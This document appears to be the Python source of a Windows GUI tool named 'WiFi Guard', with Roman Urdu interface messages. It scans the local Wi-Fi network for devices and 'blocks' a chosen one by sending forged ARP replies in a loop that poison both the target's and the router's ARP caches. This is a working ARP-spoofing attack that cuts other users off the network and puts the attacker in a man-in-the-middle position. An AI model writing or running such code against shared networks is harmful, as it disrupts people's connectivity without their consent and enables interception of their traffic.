import time
import socket
import threading
import subprocess

try:
    from scapy.all import ARP, Ether, srp, sendp, conf, get_working_ifaces
    SCAPY_IMPORTED = True
except Exception:
    SCAPY_IMPORTED = False

def get_network_info():
    gw_ip = None
    loc_ip = None
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        s.connect(("8.8.8.8", 80))
        loc_ip = s.getsockname()[0]
        s.close()
    except Exception:
        pass

    try:
        out = subprocess.check_output("ipconfig", shell=True, creationflags=0x08000000).decode(errors="ignore")
        for line in out.splitlines():
            if "Default Gateway" in line and ":" in line:
                gw = line.split(":")[-1].strip()
                if gw and "." in gw:
                    gw_ip = gw
                    if loc_ip and gw.split(".")[:3] == loc_ip.split(".")[:3]:
                        break
    except Exception:
        pass
    return gw_ip, loc_ip

def find_matching_iface(local_ip):
    if not SCAPY_IMPORTED or not local_ip:
        return None
    try:
        for iface in get_working_ifaces():
            if getattr(iface, "ip", None) == local_ip:
                sock = conf.L2socket(iface=iface)
                sock.close()
                conf.iface = iface
                return iface
    except Exception:
        pass
    return None

def scan_devices(gateway_ip, active_iface, layer2_ready):
    prefix = ".".join(gateway_ip.split(".")[:3]) + "."
    devices = {}

    if layer2_ready and active_iface:
        try:
            ans, _ = srp(
                Ether(dst="ff:ff:ff:ff:ff:ff") / ARP(pdst=prefix + "1/24"),
                iface=active_iface,
                timeout=2,
                verbose=0
            )
            for _, rcv in ans:
                devices[rcv.psrc] = rcv.hwsrc.upper()
        except Exception:
            pass

    if not devices:
        def ping_ip(target):
            subprocess.run(
                ["ping", "-n", "1", "-w", "200", target],
                stdout=subprocess.DEVNULL,
                stderr=subprocess.DEVNULL,
                creationflags=0x08000000
            )
        threads = [threading.Thread(target=ping_ip, args=(f"{prefix}{i}",)) for i in range(1, 255)]
        for t in threads:
            t.start()
        for t in threads:
            t.join()

        arp_out = subprocess.check_output("arp -a", shell=True, creationflags=0x08000000).decode(errors="ignore")
        for line in arp_out.splitlines():
            parts = line.split()
            if len(parts) >= 3 and parts[0].startswith(prefix) and "-" in parts[1]:
                ip = parts[0]
                mac = parts[1].replace("-", ":").upper()
                if mac != "FF:FF:FF:FF:FF:FF":
                    devices[ip] = mac

    results = []
    gateway_mac = None
    for ip in sorted(devices.keys(), key=lambda x: int(x.split(".")[-1])):
        mac = devices[ip]
        if ip == gateway_ip:
            gateway_mac = mac
            name = "Wi-Fi Router (Gateway)"
        else:
            try:
                name = socket.gethostbyaddr(ip)[0]
            except Exception:
                name = "Connected Device"
        results.append((ip, mac, name))
    return results, gateway_mac

def arp_cut_loop(target_ip, target_mac, gateway_ip, gateway_mac, active_iface, stop_event):
    pkt_to_target = Ether(dst=target_mac) / ARP(op=2, pdst=target_ip, hwdst=target_mac, psrc=gateway_ip)
    pkt_to_gateway = Ether(dst=gateway_mac) / ARP(op=2, pdst=gateway_ip, hwdst=gateway_mac, psrc=target_ip) if gateway_mac else None
    while not stop_event.is_set():
        try:
            sendp(pkt_to_target, iface=active_iface, verbose=0)
            if pkt_to_gateway:
                sendp(pkt_to_gateway, iface=active_iface, verbose=0)
        except Exception:
            pass
        time.sleep(1.5)
import threading
import webbrowser
import tkinter as tk
from tkinter import ttk, messagebox
from net_scanner import get_network_info, find_matching_iface, scan_devices, arp_cut_loop

class WiFiGuardApp:
    def __init__(self, root):
        self.root = root
        self.root.title("WiFi Guard - Network Device Blocker")
        self.root.geometry("640x480")
        self.root.resizable(False, False)

        self.blocked_devices = {}
        self.gateway_ip, self.local_ip = get_network_info()
        self.gateway_mac = None
        self.active_iface = find_matching_iface(self.local_ip)
        self.layer2_ready = self.active_iface is not None

        # Header Info
        top_frame = tk.Frame(root, bg="#1e293b", pady=10)
        top_frame.pack(fill="x")
        tk.Label(top_frame, text="WiFi Guard - Connected Devices Controller", fg="#38bdf8", bg="#1e293b", font=("Arial", 12, "bold")).pack()
        iface_name = getattr(self.active_iface, "description", "Standard Mode") if self.active_iface else "Standard Mode"
        self.info_label = tk.Label(
            top_frame,
            text=f"Router IP: {self.gateway_ip or 'Not Found'} | PC IP: {self.local_ip or 'N/A'} | Adapter: {iface_name[:35]}",
            fg="#cbd5e1",
            bg="#1e293b",
            font=("Arial", 8)
        )
        self.info_label.pack()

        # Buttons Frame
        btn_frame = tk.Frame(root, pady=8)
        btn_frame.pack(fill="x", padx=15)
        self.btn_scan = tk.Button(btn_frame, text="Scan WiFi Devices", bg="#0284c7", fg="white", font=("Arial", 9, "bold"), padx=10, command=self.start_scan)
        self.btn_scan.pack(side="left")

        self.btn_block = tk.Button(btn_frame, text="Block Selected", bg="#dc2626", fg="white", font=("Arial", 9, "bold"), padx=10, command=self.block_selected)
        self.btn_block.pack(side="left", padx=8)

        self.btn_unblock = tk.Button(btn_frame, text="Unblock Selected", bg="#16a34a", fg="white", font=("Arial", 9, "bold"), padx=10, command=self.unblock_selected)
        self.btn_unblock.pack(side="left")

        self.btn_npcap = tk.Button(btn_frame, text="Npcap Setup", bg="#f59e0b", fg="black", font=("Arial", 8, "bold"), padx=8, command=lambda: webbrowser.open("https://npcap.com"))
        self.btn_npcap.pack(side="right")

        # Device Table
        cols = ("IP Address", "MAC Address", "Device / Hostname", "Status")
        self.tree = ttk.Treeview(root, columns=cols, show="headings", height=13)
        for col in cols:
            self.tree.heading(col, text=col)
        self.tree.column("IP Address", width=130)
        self.tree.column("MAC Address", width=155)
        self.tree.column("Device / Hostname", width=200)
        self.tree.column("Status", width=115)
        self.tree.pack(padx=15, pady=5, fill="both")

        # Status Bar
        mode_msg = "Ready (Live ARP Block Active)" if self.layer2_ready else "Ready (Safe Scan Mode - Install Npcap with WinPcap Mode for Live Cut)"
        self.status_label = tk.Label(root, text=mode_msg, fg="blue", font=("Arial", 9))
        self.status_label.pack(pady=5)

    def start_scan(self):
        self.gateway_ip, self.local_ip = get_network_info()
        if not self.active_iface:
            self.active_iface = find_matching_iface(self.local_ip)
            self.layer2_ready = self.active_iface is not None

        if not self.gateway_ip:
            messagebox.showerror("Error", "Wi-Fi Router (Gateway) nahi mila! Check karein ke Wi-Fi connected hai.")
            return
        self.btn_scan.config(state="disabled")
        self.status_label.config(text="Wi-Fi devices scan ho rahe hain...", fg="orange")
        threading.Thread(target=self.run_scan_thread, daemon=True).start()

    def run_scan_thread(self):
        try:
            for item in self.tree.get_children():
                self.tree.delete(item)
            results, gw_mac = scan_devices(self.gateway_ip, self.active_iface, self.layer2_ready)
            if gw_mac:
                self.gateway_mac = gw_mac
            for ip, mac, name in results:
                if ip == self.gateway_ip:
                    status = "Router"
                else:
                    status = "BLOCKED" if ip in self.blocked_devices else "Active"
                self.tree.insert("", "end", values=(ip, mac, name, status))
            self.status_label.config(text=f"Scan Mukammal! {len(results)} devices mile.", fg="green")
        except Exception as e:
            self.status_label.config(text=f"Error: {str(e)}", fg="red")
        finally:
            self.btn_scan.config(state="normal")

    def block_selected(self):
        selected = self.tree.selection()
        if not selected:
            messagebox.showinfo("Select Device", "Pehle list mein se kisi device par click karein!")
            return
        vals = self.tree.item(selected[0], "values")
        ip, mac, name, _ = vals
        if ip == self.gateway_ip:
            messagebox.showerror("Error", "Router ko block nahi kar sakte!")
            return

        if not self.layer2_ready:
            self.root.clipboard_clear()
            self.root.clipboard_append(mac)
            if messagebox.askyesno("Adapter Mode Notice", f"Npcap WinPcap-compatible driver active nahi hai.\n\nDevice ka MAC ({mac}) copy kar liya gaya hai!\nKya aap Router Page khol kar isay permanent block karna chahte hain?"):
                webbrowser.open(f"http://{self.gateway_ip}")
            return

        if ip in self.blocked_devices:
            return

        stop_event = threading.Event()
        self.blocked_devices[ip] = (mac, stop_event)
        threading.Thread(
            target=arp_cut_loop,
            args=(ip, mac, self.gateway_ip, self.gateway_mac, self.active_iface, stop_event),
            daemon=True
        ).start()
        self.tree.item(selected[0], values=(ip, mac, name, "BLOCKED"))
        self.status_label.config(text=f"{ip} ({name}) ka internet block kar diya gaya hai!", fg="red")

    def unblock_selected(self):
        selected = self.tree.selection()
        if not selected:
            return
        vals = self.tree.item(selected[0], "values")
        ip, mac, name, _ = vals
        if ip in self.blocked_devices:
            _, stop_event = self.blocked_devices.pop(ip)
            stop_event.set()
            self.tree.item(selected[0], values=(ip, mac, name, "Active"))
            self.status_label.config(text=f"{ip} ko unblock kar diya gaya hai.", fg="green")

    def on_close(self):
        for _, (_, stop_event) in self.blocked_devices.items():
            stop_event.set()
        self.root.destroy()

if __name__ == "__main__":
    root = tk.Tk()
    app = WiFiGuardApp(root)
    root.protocol("WM_DELETE_WINDOW", app.on_close)
    root.mainloop()
